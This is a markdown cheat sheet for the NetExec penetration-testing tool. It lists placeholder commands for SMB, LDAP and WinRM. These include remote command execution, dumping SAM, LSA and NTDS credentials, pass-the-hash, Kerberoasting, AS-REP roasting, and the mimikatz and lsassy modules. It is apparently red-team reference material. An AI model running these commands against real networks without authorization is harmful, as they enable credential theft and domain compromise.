# NetExec (`nxc`)

NetExec (`nxc`) is the successor to CrackMapExec (CME) for **protocol enumeration and credential validation** across `smb`, `ldap`, `winrm`, `mssql`, `rdp`, `ssh`, and `ftp`. For LDAP/SAMR object and ACL modifications, see [BloodyAD](bloodyad.md); for attack-path graphing, see [BloodHound & SharpHound](bloodhound.md).

## Installation

```bash
pip install netexec
# or
sudo apt install netexec
```

## Core Usage

```bash
nxc <PROTOCOL> <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' [OPTIONS]
```

## SMB

```bash
# Validate creds across subnet
nxc smb <TARGET_CIDR> -u '<USERNAME>' -p '<PASSWORD>'

# Check local admin (shows Pwn3d!)
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'

# Execute CMD / PowerShell
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -X 'Get-Process'

# Dump SAM / LSA / NTDS
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --lsa
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds

# Spider shares
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus

# Pass-the-Hash
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
nxc smb <TARGET_CIDR> -u '<USERNAME>' -H '<NT_HASH>' --local-auth
```

## LDAP

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --kerberoasting <KERBEROAST_OUTPUT>
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --asreproast <ASREP_OUTPUT>
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound -c All
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --password-not-required
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --admin-count
```

## WinRM

```bash
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
```

## Common Modules

```bash
nxc smb -L
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M mimikatz
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_autologin
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M procdump
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M rdp
```
